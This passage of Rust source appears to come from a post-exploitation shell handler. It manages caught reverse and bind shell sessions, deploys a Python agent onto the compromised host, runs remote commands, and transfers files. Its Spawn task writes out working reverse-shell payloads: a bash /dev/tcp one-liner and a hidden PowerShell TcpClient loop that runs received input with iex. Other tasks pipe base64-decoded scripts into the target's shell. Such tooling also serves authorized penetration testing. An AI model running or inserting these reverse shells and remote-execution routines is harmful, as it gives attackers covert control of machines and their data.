            self.python_bin = self.bin("python3").or_else(|| self.bin("python"));
            if self.python_bin.is_some() {
                self.boot_steps.push_back(BootStep::PythonVersion);
                self.boot_steps.push_back(BootStep::Done);
                self.next_boot_step(app);
                return;
            }
            app.logger.error("Cannot deploy agent with remote Python.");
            self.fallback_readline(app);
            return;
        }
        if self.os == Some(Os::Unix)
            && self.python_version.is_some()
            && !self.agent
            && self.upgrade_attempted
        {
            self.attempt_deploy_agent(app);
            return;
        }
        if self.os == Some(Os::Windows)
            && self.session_type != SessionType::Pty
            && !app.options.no_upgrade
            && !self.upgrade_attempted
        {
            self.upgrade_attempted = true;
            self.session_type = SessionType::Readline;
            app.logger.info("Added readline support...");
        }
        // If the probe already detected a PTY on the target.
        if self.tty.is_some() && self.session_type != SessionType::Pty {
            self.session_type = SessionType::Pty;
            self.pty_ready = true;
        }
        self.finish_boot(app, true);
    }

    fn attempt_deploy_agent(&mut self, app: &mut App) {
        let version = self.python_version.unwrap_or((0, 0, 0));
        let can_deploy = version >= (2, 3, 0);
        if !can_deploy {
            app.logger.error("Cannot deploy agent with remote Python.");
            self.upgrade_attempted = false;
            self.fallback_readline(app);
            return;
        }
        let shell = self
            .bin("bash")
            .or_else(|| self.bin("sh"))
            .unwrap_or_else(|| "/bin/sh".to_string());
        let sh_path = self
            .bin("sh")
            .or_else(|| self.bin("bash"))
            .unwrap_or_else(|| "/bin/sh".to_string());
        let py = self.python_bin.clone().unwrap_or_default();
        let python3 = version.0 >= 3;
        let deploy = match agent::deploy_command(
            &py,
            &shell,
            &sh_path,
            app.options.network_buffer_size,
            python3,
        ) {
            Ok(d) => d,
            Err(e) => {
                app.logger.error(&format!("Agent build failed: {e}"));
                self.fallback_readline(app);
                return;
            }
        };
        app.logger.debug("Attempting to deploy Python Agent...");
        let cmd = format!(
            "export TERM=xterm-256color; export SHELL={}; {}\n",
            util::shell_quote(&shell),
            deploy
        );
        self.send_bytes(cmd.as_bytes());
        let now = Instant::now();
        self.pending = Some(PendingShell {
            tag: PendingKindTag::DeployAgent,
            kind: PendingKind::Raw {
                expect: Expect::DeployAgent,
            },
            buffer: Vec::new(),
            deadline: now + Duration::from_secs(app.options.timeout_long.max(1)),
            max_capture: 4 * 1024 * 1024,
            truncated: false,
        });
    }

    fn try_finish_deploy(&mut self, app: &mut App) -> bool {
        let Some(pending) = self.pending.as_ref() else {
            return false;
        };
        // Find a complete SHELL frame anywhere in the buffer.
        let buf = &pending.buffer;
        let mut found: Option<(usize, Frame)> = None;
        let mut pos = 0usize;
        while pos + 3 <= buf.len() {
            let len = u16::from_be_bytes([buf[pos], buf[pos + 1]]) as usize;
            if len == 0 || len > messenger::MAX_PAYLOAD + 1 {
                pos += 1;
                continue;
            }
            if buf[pos + 2] != messenger::SHELL {
                pos += 1;
                continue;
            }
            let total = 2 + len;
            if pos + total > buf.len() {
                // Incomplete candidate; wait for more data.
                return false;
            }
            let data = buf[pos + 3..pos + total].to_vec();
            found = Some((
                pos,
                Frame {
                    kind: messenger::SHELL,
                    data,
                },
            ));
            break;
        }
        let Some((start, frame)) = found else {
            return false;
        };
        let rest = pending.buffer[start..].to_vec();
        let pending = match self.pending.take() {
            Some(p) => p,
            None => return false,
        };
        let _ = pending;
        self.agent = true;
        self.session_type = SessionType::Pty;
        self.interactive = true;
        self.echoing = true;
        self.pty_ready = true;
        self.prompt = frame.data.clone();
        self.messenger.reset();
        match self.messenger.feed(&rest) {
            Ok(frames) => {
                for frame in frames {
                    if frame.kind == messenger::SHELL && !frame.data.is_empty() {
                        self.prompt = frame.data;
                    }
                }
            }
            Err(e) => app
                .logger
                .debug(&format!("agent frame parse after deploy: {e}")),
        }
        app.logger.info("Agent deployed via Python");
        self.send_resize(app);
        self.finish_boot(app, true);
        true
    }

    fn fallback_readline(&mut self, app: &mut App) {
        app.logger.info("Readline support enabled");
        self.session_type = SessionType::Readline;
        self.pty_ready = false;
        self.finish_boot(app, true);
    }

    fn finish_boot(&mut self, app: &mut App, _ready: bool) {
        // Ensure name and directory are final.
        if self.hostname.is_empty() {
            self.hostname = self.peer_ip.clone();
        }
        self.rebuild_name();
        let base = app.options.basedir.clone();
        let safe = self.name.replace(['/', '\\'], "_");
        self.directory = base.join("sessions").join(&safe);
        let dir = self.directory.clone();
        if let Err(e) = self.log.activate(&dir, &self.user, &app.options) {
            app.logger
                .debug(&format!("cannot activate session log: {e}"));
        }
        if !self.prompt.is_empty() {
            self.log.record(&self.prompt.clone(), false);
        }
        self.booting = false;
        self.is_new = false;
        self.send_resize(app);
        app.logger.info(&format!(
            "[New {} Shell] => Session ID <{}> {}@{} ({})",
            match self.source {
                "reverse" => "Reverse",
                _ => "Bind",
            },
            self.id,
            if self.user.is_empty() {
                "N/A"
            } else {
                &self.user
            },
            self.name,
            self.session_type.as_str()
        ));
        app.on_session_ready(self.id);
        self.drive_tasks(app);
    }

    /// Launch the configured target binary path.
    fn bin(&self, name: &str) -> Option<String> {
        self.bins
            .get(name)
            .and_then(|v| v.clone())
            .filter(|p| !p.is_empty())
    }

    // ---------------------------------------------------------------------
    // Shell exec helpers
    // ---------------------------------------------------------------------

    /// Send a marker-wrapped shell command and wait for completion.
    fn start_marker_exec(
        &mut self,
        _app: &mut App,
        cmd: &str,
        tag: PendingKindTag,
        timeout_secs: u64,
        max_capture: usize,
    ) {
        let name1 = util::rand_alpha(10).unwrap_or_else(|_| "aaaaaaaaaa".to_string());
        let val1 = util::rand_alpha(10).unwrap_or_else(|_| "bbbbbbbbbb".to_string());
        let name2 = util::rand_alpha(10).unwrap_or_else(|_| "cccccccccc".to_string());
        let val2 = util::rand_alpha(10).unwrap_or_else(|_| "dddddddddd".to_string());
        let os = self.os.unwrap_or(Os::Unix);
        let payload = match (os, self.subtype) {
            (Os::Unix, _) => format!(
                " {name1}={val1} {name2}={val2};printf ${name1}${name2};{cmd};printf ${name2}${name1}\n"
            ),
            (Os::Windows, Some(ShellSubtype::Psh)) => format!(
                "$env:{name1}=\"{val1}\";$env:{name2}=\"{val2}\"\r\necho $env:{name1}$env:{name2};{cmd};echo $env:{name2}$env:{name1}\r\n"
            ),
            (Os::Windows, _) => format!(
                "set {name1}={val1}&set {name2}={val2}\r\necho %{name1}%%{name2}%&{cmd}&echo %{name2}%%{name1}%\r\n"
            ),
        };
        self.send_bytes(payload.as_bytes());
        let now = Instant::now();
        self.pending = Some(PendingShell {
            tag,
            kind: PendingKind::Marker {
                start: format!("{val1}{val2}"),
                end: format!("{val2}{val1}"),
            },
            buffer: Vec::new(),
            deadline: now + Duration::from_secs(timeout_secs.max(1)),
            max_capture,
            truncated: false,
        });
    }

    /// Start an agent EXEC job.
    pub fn start_agent_job(
        &mut self,
        app: &mut App,
        cmd: &str,
        kind: u8,
        purpose: AgentPurpose,
        deadline: Option<Instant>,
    ) {
        let max_cmd = app.options.max_agent_command();
        if cmd.len() > max_cmd {
            app.logger.error(&format!(
                "Command too long for agent: {} bytes (max {})",
                cmd.len(),
                max_cmd
            ));
            return;
        }
        let stdin_id = self.next_stream_id();
        let stdout_id = self.next_stream_id();
        let stderr_id = self.next_stream_id();
        match messenger::exec_frame(kind, stdin_id, stdout_id, stderr_id, cmd.as_bytes()) {
            Ok(frame) => self.send_bytes(&frame),
            Err(e) => {
                app.logger.error(&format!("agent exec frame failed: {e}"));
                return;
            }
        }
        // Close stdin (no input) unless the caller streams data.
        if let Ok(close) = messenger::stream_frame(stdin_id, &[]) {
            self.send_bytes(&close);
        }
        self.agent_job = Some(AgentJob {
            purpose,
            stdout_id,
            stderr_id,
            out: Vec::new(),
            err: Vec::new(),
            out_closed: false,
            err_closed: false,
            deadline,
            max_capture: MAX_CAPTURE,
            truncated: false,
        });
    }

    fn next_stream_id(&mut self) -> [u8; 2] {
        self.stream_next = self.stream_next.wrapping_add(1);
        if self.stream_next == 0 {
            self.stream_next = 1;
        }
        self.stream_next.to_be_bytes()
    }

    fn send_resize(&mut self, app: &App) {
        if !self.agent {
            return;
        }
        let (cols, rows) = crate::platform::terminal_size();
        let _ = app;
        if let Ok(frame) = messenger::resize_frame(rows as u16, cols as u16) {
            self.send_bytes(&frame);
        }
    }

    /// Propagate a host terminal resize to an agent session.
    pub fn on_host_resize(&mut self) {
        if self.agent {
            let (cols, rows) = crate::platform::terminal_size();
            if let Ok(frame) = messenger::resize_frame(rows as u16, cols as u16) {
                self.send_bytes(&frame);
            }
        }
    }

    /// Send raw shell input from the attached terminal.
    pub fn send_terminal_input(&mut self, app: &mut App, data: &[u8], record: bool) {
        if record {
            self.log.record(data, true);
        }
        if self.agent {
            if let Ok(frame) = messenger::shell_frame(data) {
                self.send_bytes(&frame);
            }
        } else {
            self.send_bytes(data);
        }
        let _ = app;
    }

    /// Send a line to a Readline session.
    pub fn send_line(&mut self, line: &str) {
        let mut data = line.as_bytes().to_vec();
        data.push(b'\n');
        self.log.record(&data, true);
        if self.agent {
            if let Ok(frame) = messenger::shell_frame(&data) {
                self.send_bytes(&frame);
            }
        } else {
            self.send_bytes(&data);
        }
    }

    // ---------------------------------------------------------------------
    // Timers
    // ---------------------------------------------------------------------

    /// Advance timeouts; returns next deadline if any.
    pub fn tick(&mut self, app: &mut App) -> Option<Instant> {
        let now = Instant::now();
        if let Some(pending) = self.pending.as_ref() {
            if now >= pending.deadline {
                if matches!(
                    pending.kind,
                    PendingKind::Raw {
                        expect: Expect::Determine { .. }
                    }
                ) {
                    self.closed = true;
                    return None;
                }
                let tag = pending.tag.clone();
                if tag == PendingKindTag::DeployAgent {
                    app.logger
                        .error("The shell became unresponsive during agent deployment");
                    self.pending = None;
                    self.upgrade_attempted = true;
                    self.fallback_readline(app);
                } else {
                    self.complete_pending(app, PendingOutcome::Failed);
                }
            }
        }
        if let Some(job) = self.agent_job.as_ref() {
            if let Some(deadline) = job.deadline {
                if now >= deadline {
                    app.logger.debug("Agent exec timed out");
                    self.finish_agent_job(app, Some("timeout".to_string()));
                }
            }
        }
        if self.ready() {
            self.drive_tasks(app);
        }
        if self.ready() {
            if let Some(pending) = self.pending.as_ref() {
                return Some(pending.deadline);
            }
            if let Some(job) = self.agent_job.as_ref() {
                return job.deadline;
            }
        }
        None
    }

    /// Force a session upgrade from the menu.
    pub fn force_upgrade(&mut self, app: &mut App) {
        if self.agent {
            app.logger.warn("Python Agent is already deployed");
            return;
        }
        if self.os == Some(Os::Windows) {
            self.tasks.push_back(Task::Upgrade);
            self.drive_tasks(app);
            return;
        }
        self.upgrade_attempted = true;
        self.python_bin = self.bin("python3").or_else(|| self.bin("python"));
        if self.python_bin.is_some() {
            self.boot_steps.push_front(BootStep::PythonVersion);
            self.boot_steps.push_front(BootStep::Done);
            self.pending = None;
            self.agent_job = None;
            self.next_boot_step(app);
        } else {
            app.logger.error("Cannot deploy agent with remote Python.");
            self.fallback_readline(app);
        }
    }

    // ---------------------------------------------------------------------
    // Task machinery
    // ---------------------------------------------------------------------

    fn drive_tasks(&mut self, app: &mut App) {
        if !self.ready()
            || self.pending.is_some()
            || self.agent_job.is_some()
            || self.current_task.is_some()
            || self.preparing_upload
        {
            return;
        }
        let Some(task) = self.tasks.pop_front() else {
            return;
        };
        match task {
            Task::ExecPrint(cmd) => {
                self.current_task = Some(TaskRun::ExecPrint);
                if self.agent {
                    self.start_agent_job(app, &cmd, b'S', AgentPurpose::Print, None);
                } else {
                    self.start_marker_exec(
                        app,
                        &cmd,
                        PendingKindTag::Task,
                        app.options.timeout_long,
                        MAX_CAPTURE,
                    );
                }
            }
            Task::ExecCollect { cmd, mcp } => {
                self.current_task = Some(TaskRun::ExecCollect { mcp });
                if self.agent {
                    self.start_agent_job(
                        app,
                        &cmd,
                        b'S',
                        AgentPurpose::Collect,
                        Some(
                            Instant::now() + Duration::from_secs(app.options.timeout_short.max(1)),
                        ),
                    );
                } else {
                    self.start_marker_exec(
                        app,
                        &cmd,
                        PendingKindTag::Task,
                        app.options.timeout_short,
                        MAX_CAPTURE,
                    );
                }
            }
            Task::Upload {
                items,
                remote_dir,
                mcp,
            } => {
                // Prepare files on the worker pool (HTTP downloads, tar packing).
                let options = app.options.clone();
                let session_id = self.id;
                let mcp_for_err = mcp.clone();
                let mcp_for_job = mcp.clone();
                self.preparing_upload = true;
                let submitted = app.worker.submit(move || {
                    let prepared = crate::transfer::upload::prepare_upload_items(&items, &options);
                    Box::new(move |app| match prepared {
                        Ok(files) => {
                            app.queue_session_task(
                                session_id,
                                Task::UploadPrepared {
                                    files,
                                    remote_dir,
                                    mcp: mcp_for_job,
                                },
                            );
                        }
                        Err(e) => {
                            app.logger.error(&format!("upload preparation failed: {e}"));
                            app.clear_session_upload_prep(session_id);
                            if let Some(p) = mcp_for_err {
                                app.mcp_complete_upload(&p, Err(e.to_string()));
                            }
                        }
                    })
                });
                if !submitted {
                    self.preparing_upload = false;
                    app.logger.error("Worker queue is full; upload rejected");
                    if let Some(p) = mcp {
                        app.mcp_complete_upload(&p, Err("worker queue is full".to_string()));
                    }
                }
            }
            Task::UploadPrepared {
                files,
                remote_dir,
                mcp,
            } => {
                if self.agent && self.os == Some(Os::Unix) && self.session_type == SessionType::Pty
                {
                    // fallthrough handled by Upload run below using agent path
                }
                let remote_dir = remote_dir
                    .or_else(|| self.cwd_cache.clone())
                    .unwrap_or_else(|| self.default_remote_dir());
                self.current_task = Some(TaskRun::Upload {
                    files,
                    remote_dir,
                    index: 0,
                    stage: UploadStage::Finalize {
                        temp_path: String::new(),
                        dest_path: String::new(),
                        is_archive: false,
                        remote_dir: String::new(),
                    },
                    mcp,
                    uploaded: Vec::new(),
                });
                self.start_next_upload(app);
            }
            Task::Download {
                items,
                dest,
                open_after,
                mcp,
            } => {
                let dest = dest
                    .or_else(|| {
                        if !app.options.download_folder.is_empty() {
                            Some(app.options.download_folder.clone())
                        } else {
                            None
                        }
                    })
                    .map(PathBuf::from)
                    .unwrap_or_else(|| {
                        std::env::current_dir().unwrap_or_else(|_| PathBuf::from("."))
                    });
                let command = self.build_download_command(&items);
                self.current_task = Some(TaskRun::Download {
                    items,
                    dest,
                    open_after,
                    mcp,
                });
                if self.agent && self.os == Some(Os::Unix) {
                    self.start_agent_job(app, &command, b'S', AgentPurpose::Collect, None);
                } else {
                    self.start_marker_exec(
                        app,
                        &command,
                        PendingKindTag::Task,
                        app.options.timeout_long,
                        MAX_CAPTURE,
                    );
                }
            }
            Task::Script { content } => {
                if self.os == Some(Os::Unix) {
                    use base64::Engine;
                    let b64 = base64::engine::general_purpose::STANDARD.encode(&content);
                    let shell = self.bin("sh").unwrap_or_else(|| "/bin/sh".to_string());
                    let cmd = format!("printf '%s' '{}' | base64 -d | {}", b64, shell);
                    self.current_task = Some(TaskRun::Script);
                    if self.agent {
                        self.start_agent_job(app, &cmd, b'S', AgentPurpose::Print, None);
                    } else {
                        self.start_marker_exec(
                            app,
                            &cmd,
                            PendingKindTag::Task,
                            app.options.timeout_long,
                            MAX_CAPTURE,
                        );
                    }
                } else {
                    app.logger.error("script is supported on Unix targets only");
                }
            }
            Task::Spawn { port, host } => {
                let host = host.unwrap_or_else(|| self.local_host.clone());
                let port = port.unwrap_or(self.local_port);
                let cmd = match self.os {
                    Some(Os::Unix) => format!(
                        "(bash >& /dev/tcp/{host}/{port} 0>&1) &"
                    ),
                    Some(Os::Windows) => format!(
                        "powershell -nop -w hidden -c \"$c=New-Object Net.Sockets.TcpClient('{host}',{port});$s=$c.GetStream();[byte[]]$b=0..65535|%{{0}};while(($i=$s.Read($b,0,$b.Length)) -ne 0){{$d=(New-Object Text.ASCIIEncoding).GetString($b,0,$i);$r=(iex $d 2>&1|Out-String)+'PS '+(pwd).Path+'> ';$x=([Text.Encoding]::ASCII).GetBytes($r);$s.Write($x,0,$x.Length);$s.Flush()}}\" &"
                    ),
                    None => return,
                };
                app.logger
                    .info(&format!("Spawning new shell to {}:{}", host, port));
                self.current_task = Some(TaskRun::Spawn);
                if self.agent {
                    self.start_agent_job(app, &cmd, b'S', AgentPurpose::Print, None);
                } else {
                    self.start_marker_exec(
                        app,
                        &cmd,
                        PendingKindTag::Task,
                        app.options.timeout_short,
                        MAX_CAPTURE,
                    );
                }
            }
            Task::Upgrade => {
                if self.os == Some(Os::Windows) && self.session_type != SessionType::Pty {
                    let url = crate::modules::urls::url("conptyshell").unwrap_or("");
                    self.push_upload(vec![url.to_string()], None);
                } else {
                    self.force_upgrade(app);
                }
            }
            Task::PortFwd {
                lhost,
                lport,
                rhost,
                rport,
            } => {
                app.start_portfwd(self.id, &lhost, lport, &rhost, rport);
            }
            Task::ChangeCwd { path } => {
                let clean = util::shell_unescape(&path);
                let cmd = match self.os {
                    Some(Os::Windows) => format!("cd /d \"{}\" && cd", path.replace('"', "")),
                    _ => format!("cd {} && pwd", util::shell_quote(&clean)),
                };
                self.current_task = Some(TaskRun::ChangeCwd { path });
                if self.agent {
                    self.start_agent_job(
                        app,
                        &cmd,
                        b'S',
                        AgentPurpose::Collect,
                        Some(
                            Instant::now() + Duration::from_secs(app.options.timeout_short.max(1)),
                        ),
                    );
                } else {
                    self.start_marker_exec(
                        app,
                        &cmd,
                        PendingKindTag::Task,
                        app.options.timeout_short,
                        MAX_CAPTURE,
                    );
                }
            }
        }
    }

    fn default_remote_dir(&self) -> String {
        match self.os {
            Some(Os::Windows) => ".".to_string(),
            _ => self.cwd_cache.clone().unwrap_or_else(|| ".".to_string()),
        }
    }

    fn build_download_command(&self, items: &[String]) -> String {
        match self.os {
            Some(Os::Windows) => {
                let path = items.first().cloned().unwrap_or_default();
                format!(
                    "powershell -NoProfile -Command \"[Convert]::ToBase64String([IO.File]::ReadAllBytes('{}'))\"",
                    path.replace('\'', "''")
                )
            }
            _ => {
                let mut quoted = Vec::new();
                for item in items {
                    if item.contains('*') || item.contains('?') || item.contains('[') {
                        quoted.push(item.clone());
                    } else {
                        quoted.push(util::shell_quote(item));
                    }
                }
                format!("tar czf - -- {} 2>/dev/null | base64", quoted.join(" "))
            }
        }
    }

    fn handle_task_result(&mut self, app: &mut App, outcome: PendingOutcome) {
        let Some(run) = self.current_task.take() else {
            return;
        };
        let failed = matches!(&outcome, PendingOutcome::Failed);
        let text = match outcome {
            PendingOutcome::Text(t) => t,
            PendingOutcome::Failed => String::new(),
        };
        match run {
            TaskRun::ExecPrint => {
                if !text.is_empty() {
                    let mut out = std::io::stdout();
                    let _ = out.write_all(text.as_bytes());
                    let _ = out.write_all(b"\n");
                    let _ = out.flush();
                }
            }
            TaskRun::ExecCollect { mcp } => {
                if failed {
                    app.mcp_complete_exec(
                        &mcp,
                        Err("exec failed or session not ready".to_string()),
                    );
                } else {
                    app.mcp_complete_exec(&mcp, Ok(text));
                }
            }
            TaskRun::Script | TaskRun::Spawn => {
                if !text.is_empty() {
                    let mut out = std::io::stdout();
                    let _ = out.write_all(text.as_bytes());
                    let _ = out.flush();
                }
            }
            TaskRun::Download {
                dest,
                open_after,
                mcp,
                items,
            } => {
                self.finish_download(app, &text, &dest, open_after, mcp, &items);
            }
            TaskRun::Upload {
                files,
                remote_dir,
                index,
                stage,
                mcp,
                mut uploaded,
            } => {
                if failed {
                    app.logger.error("upload command failed");
                    if let Some(p) = mcp {
                        app.mcp_complete_upload(&p, Err("upload failed".to_string()));
                    }
                } else {
                    match stage {
                        UploadStage::Finalize {
                            dest_path,
                            is_archive,
                            remote_dir: rdir,
                            ..
                        } => {
                            if is_archive {
                                uploaded.push(rdir);
                            } else {
                                uploaded.push(dest_path);
                            }
                            self.resume_upload(app, files, remote_dir, index + 1, mcp, uploaded);
                        }
                    }
                }
            }
            TaskRun::ChangeCwd { path } => {
                self.apply_cwd_result(app, &text, &path);
            }
        }
        self.drive_tasks(app);
    }

    fn resume_upload(
        &mut self,
        app: &mut App,
        files: Vec<UploadFile>,
        remote_dir: String,
        index: usize,
        mcp: Option<McpPending>,
        uploaded: Vec<String>,
    ) {
        if index >= files.len() {
            self.uploaded_paths.extend(uploaded.iter().cloned());
            if let Some(p) = mcp {
                app.mcp_complete_upload(&p, Ok(uploaded.clone()));
            }
            return;
        }
        self.current_task = Some(TaskRun::Upload {
            files,
            remote_dir,
            index,
            stage: UploadStage::Finalize {
                temp_path: String::new(),
                dest_path: String::new(),
                is_archive: false,
                remote_dir: String::new(),
            },
            mcp,
            uploaded,
        });
        self.start_next_upload(app);
    }

    fn start_next_upload(&mut self, app: &mut App) {
        let Some(TaskRun::Upload {
            files,
            remote_dir,
            index,
            ..
        }) = self.current_task.as_mut()
        else {
            return;
        };
        let index = *index;
        let Some(item) = files.get(index).cloned() else {
            self.current_task = None;
            self.drive_tasks(app);
            return;
        };
        let _ = remote_dir;
        // Delegate to dedicated upload streams when the agent is available.
        if self.agent && self.os == Some(Os::Unix) {
            let dest = format!("{}/{}", self.current_task_remote_dir(), item.filename);
            let temp = format!("{}.part", dest);
            let cmd = format!("base64 -d > {}", util::shell_quote(&temp));
            let b64 = {
                use base64::Engine;
                base64::engine::general_purpose::STANDARD.encode(&item.data)
            };
            let stdin_id = self.next_stream_id();
            let stdout_id = self.next_stream_id();
            let stderr_id = self.next_stream_id();
            if let Ok(frame) =
                messenger::exec_frame(b'S', stdin_id, stdout_id, stderr_id, cmd.as_bytes())
            {
                self.send_bytes(&frame);
            }
            // Stream base64 data in TLV stream frames.
            for chunk in b64
                .as_bytes()
                .chunks(messenger::MAX_PAYLOAD - messenger::STREAM_BYTES)
            {
                if let Ok(frame) = messenger::stream_frame(stdin_id, chunk) {
                    self.send_bytes(&frame);
                }
            }
            if let Ok(frame) = messenger::stream_frame(stdin_id, &[]) {
                self.send_bytes(&frame);
            }
            self.agent_job = Some(AgentJob {
                purpose: AgentPurpose::Upload,
                stdout_id,
                stderr_id,
                out: Vec::new(),
                err: Vec::new(),
                out_closed: false,
                err_closed: false,
                deadline: Some(
                    Instant::now() + Duration::from_secs(app.options.timeout_long.max(1)),
                ),
                max_capture: MAX_CAPTURE,
                truncated: false,
            });
            // Record stage for finalize.
            let rdir = self.current_task_remote_dir();
            if let Some(TaskRun::Upload { stage, .. }) = self.current_task.as_mut() {
                *stage = UploadStage::Finalize {
                    temp_path: temp.clone(),
                    dest_path: dest.clone(),
                    is_archive: item.is_archive,
                    remote_dir: rdir,
                };
            }
            return;
        }
        // Non-agent fallback: send one marker command with the base64 payload.
        use base64::Engine;
        let b64 = base64::engine::general_purpose::STANDARD.encode(&item.data);
        let remote_dir = self.current_task_remote_dir();
        let dest = format!("{}/{}", remote_dir, item.filename);
        let cmd = if item.is_archive {
            format!(
                "printf '%s' '{}' | base64 -d | tar xzf - -C {}",
                b64,
                util::shell_quote(&remote_dir)
            )
        } else {
            format!(
                "printf '%s' '{}' | base64 -d > {}",
                b64,
                util::shell_quote(&dest)
            )
        };
        if let Some(TaskRun::Upload { stage, .. }) = self.current_task.as_mut() {
            *stage = UploadStage::Finalize {
                temp_path: String::new(),
                dest_path: dest,
                is_archive: item.is_archive,
                remote_dir,
            };
        }
        self.start_marker_exec(
            app,
            &cmd,
            PendingKindTag::Task,
            app.options.timeout_long,
            MAX_CAPTURE,
        );
    }

    fn current_task_remote_dir(&self) -> String {
        if let Some(TaskRun::Upload { remote_dir, .. }) = &self.current_task {
            remote_dir.clone()
        } else {
            ".".to_string()
        }
    }

    fn finish_agent_job(&mut self, app: &mut App, error: Option<String>) {
        let Some(job) = self.agent_job.take() else {
            return;
        };
        if job.truncated {
            app.logger
                .warn("Agent command output exceeded capture limit and was truncated");
        }
        let out = decode_lossy(&job.out).trim_end().to_string();
        let err = decode_lossy(&job.err).trim_end().to_string();
        if let Some(e) = error {
            app.logger.debug(&format!("agent job ended with: {e}"));
        }
        match job.purpose {
            AgentPurpose::Print => {
                // Output already streamed to stdout; drop the finished task.
                self.current_task = None;
            }
            AgentPurpose::Upload => {
                // Finalize upload: move/extract the temp file.
                let finalize = match self.current_task.take() {
                    Some(TaskRun::Upload {
                        files,
                        remote_dir,
                        index,
                        stage,
                        mcp,
                        uploaded,
                    }) => {
                        let UploadStage::Finalize {
                            temp_path,
                            dest_path,
                            is_archive,
                            remote_dir: rdir,
                        } = stage;
                        let cmd = if is_archive {
                            format!(
                                "tar xzf {} -C {} && rm -f {}",
                                util::shell_quote(&temp_path),
                                util::shell_quote(&rdir),
                                util::shell_quote(&temp_path)
                            )
                        } else {
                            format!(
                                "mv -f {} {}",
                                util::shell_quote(&temp_path),
                                util::shell_quote(&dest_path)
                            )
                        };
                        self.current_task = Some(TaskRun::Upload {
                            files,
                            remote_dir: remote_dir.clone(),
                            index,
                            stage: UploadStage::Finalize {
                                temp_path,
                                dest_path,
                                is_archive,
                                remote_dir: rdir,
                            },
                            mcp,
                            uploaded,
                        });
                        Some(cmd)
                    }
                    other => {
                        self.current_task = other;
                        None
                    }
                };
                if let Some(cmd) = finalize {
                    self.start_agent_job(
                        app,
                        &cmd,
                        b'S',
                        AgentPurpose::Collect,
                        Some(
                            Instant::now() + Duration::from_secs(app.options.timeout_short.max(1)),
                        ),
                    );
                    // Mark a special flag so the collect result continues upload.
                    if let Some(TaskRun::Upload { stage, .. }) = self.current_task.as_mut() {
                        // keep Finalize; on completion handle_task_agent_collect will advance.
                        let _ = stage;
                    }
                } else {
                    self.drive_tasks(app);
                    return;
                }
            }
            AgentPurpose::Collect => {
                if let Some(TaskRun::Upload {
                    files,
                    remote_dir,
                    index,
                    stage,
                    mcp,
                    mut uploaded,
                }) = self.current_task.take()
                {
                    if matches!(stage, UploadStage::Finalize { .. }) {
                        uploaded.push(format!(
                            "{}/{}",
                            remote_dir,
                            files
                                .get(index)
                                .map(|f| f.filename.clone())
                                .unwrap_or_default()
                        ));
                        self.resume_upload(app, files, remote_dir, index + 1, mcp, uploaded);
                    } else {
                        self.current_task = Some(TaskRun::Upload {
                            files,
                            remote_dir,
                            index,
                            stage,
                            mcp,
                            uploaded,
                        });
                    }
                } else if let Some(TaskRun::ExecCollect { mcp }) = self.current_task.take() {
                    let mut combined = out;
                    if !err.is_empty() {
                        if !combined.is_empty() {
                            combined.push('\n');
                        }
                        combined.push_str(&err);
                    }
                    app.mcp_complete_exec(&mcp, Ok(combined));
                } else if let Some(TaskRun::Download {
                    dest,
                    open_after,
                    mcp,
                    items,
                }) = self.current_task.take()
                {
                    self.finish_download(app, &out, &dest, open_after, mcp, &items);
                } else if let Some(TaskRun::ChangeCwd { path }) = self.current_task.take() {
                    self.apply_cwd_result(app, &out, &path);
                } else if let Some(TaskRun::Script) | Some(TaskRun::Spawn) =
                    self.current_task.take()
                {
                    if !out.is_empty() {
                        let mut s = std::io::stdout();
                        let _ = s.write_all(out.as_bytes());
                        let _ = s.write_all(b"\n");
                        let _ = s.flush();
                    }
                }
            }
        }
        self.drive_tasks(app);
    }

    fn apply_cwd_result(&mut self, app: &mut App, text: &str, path: &str) {
        let result = text.trim();
        if result.is_empty() {
            app.logger
                .error(&format!("Cannot change remote directory to: {}", path));
            return;
        }
        let absolute = match self.os {
            Some(Os::Windows) => result.contains(":\\") || result.starts_with("\\\\"),
            _ => result.starts_with('/'),
        };
        if absolute {
            self.cwd_cache = Some(result.to_string());
            app.logger
                .info(&format!("Remote directory changed to: {}", result));
        } else {
            app.logger
                .error(&format!("Cannot change remote directory to: {}", path));
        }
    }

    fn finish_download(
        &mut self,
        app: &mut App,
        base64_text: &str,
        dest: &Path,
        open_after: bool,
        mcp: Option<McpPending>,
        items: &[String],
    ) {
        let result = crate::transfer::download::extract_download(
            &app.options,
            base64_text,
            dest,
            self.os == Some(Os::Windows),
            items,
        );
        match result {
            Ok(files) => {
                if let Some(p) = mcp {
                    let list: Vec<String> = files.iter().map(|p| p.display().to_string()).collect();
                    app.mcp_complete_download(&p, Ok(list));
                } else {
                    for file in &files {
                        app.logger.info(&format!("Downloaded: {}", file.display()));
                    }
                }
                if open_after {
                    for file in files.iter().take(app.options.max_open_files) {
                        if let Err(e) = crate::transfer::open::open_item(file, false) {
                            app.logger.error(&format!("open failed: {e}"));
                        }
                    }
                }
            }
            Err(e) => {
                if let Some(p) = mcp {
                    app.mcp_complete_download(&p, Err(e.to_string()));
                } else {
                    app.logger.error(&format!("download failed: {e}"));
                }
            }
        }
    }

    /// Called by App when an MCP or module upload was prepared elsewhere.
    pub fn enqueue_prepared_upload(
        &mut self,
        files: Vec<UploadFile>,
        remote_dir: Option<String>,
        mcp: Option<McpPending>,
    ) {
        self.tasks.push_back(Task::UploadPrepared {
            files,
            remote_dir,
            mcp,
        });
    }

    /// Clear the worker preparation flag once upload prep finishes.
    pub fn clear_upload_prep(&mut self) {
        self.preparing_upload = false;
    }

    /// Cleanly close the session.
    pub fn shutdown(&mut self) {
        self.closed = true;
        let _ = self.socket.shutdown(Shutdown::Both);
    }

    /// Send a raw command line for the menu `cd` handling.
    pub fn set_cwd(&mut self, path: String) {
        self.cwd_cache = Some(path);
    }
}

fn extract_between(buffer: &[u8], start: &str, end: &str) -> Option<Vec<u8>> {
    let start_bytes = start.as_bytes();
    let end_bytes = end.as_bytes();
    let start_pos = find_subslice(buffer, start_bytes)?;
    let after_start = start_pos + start_bytes.len();
    let end_rel = find_subslice(&buffer[after_start..], end_bytes)?;
    Some(buffer[after_start..after_start + end_rel].to_vec())
}

fn find_subslice(haystack: &[u8], needle: &[u8]) -> Option<usize> {
    if needle.is_empty() || needle.len() > haystack.len() {
        return None;
    }
    haystack.windows(needle.len()).position(|w| w == needle)
}

/// Outcome of a pending shell op.
enum PendingOutcome {
    Text(String),
    Failed,
}

// Keep unused helper import warning-free on non-Windows builds.
#[allow(dead_code)]
fn _path_display(path: &Path) -> String {
    path.display().to_string()
}
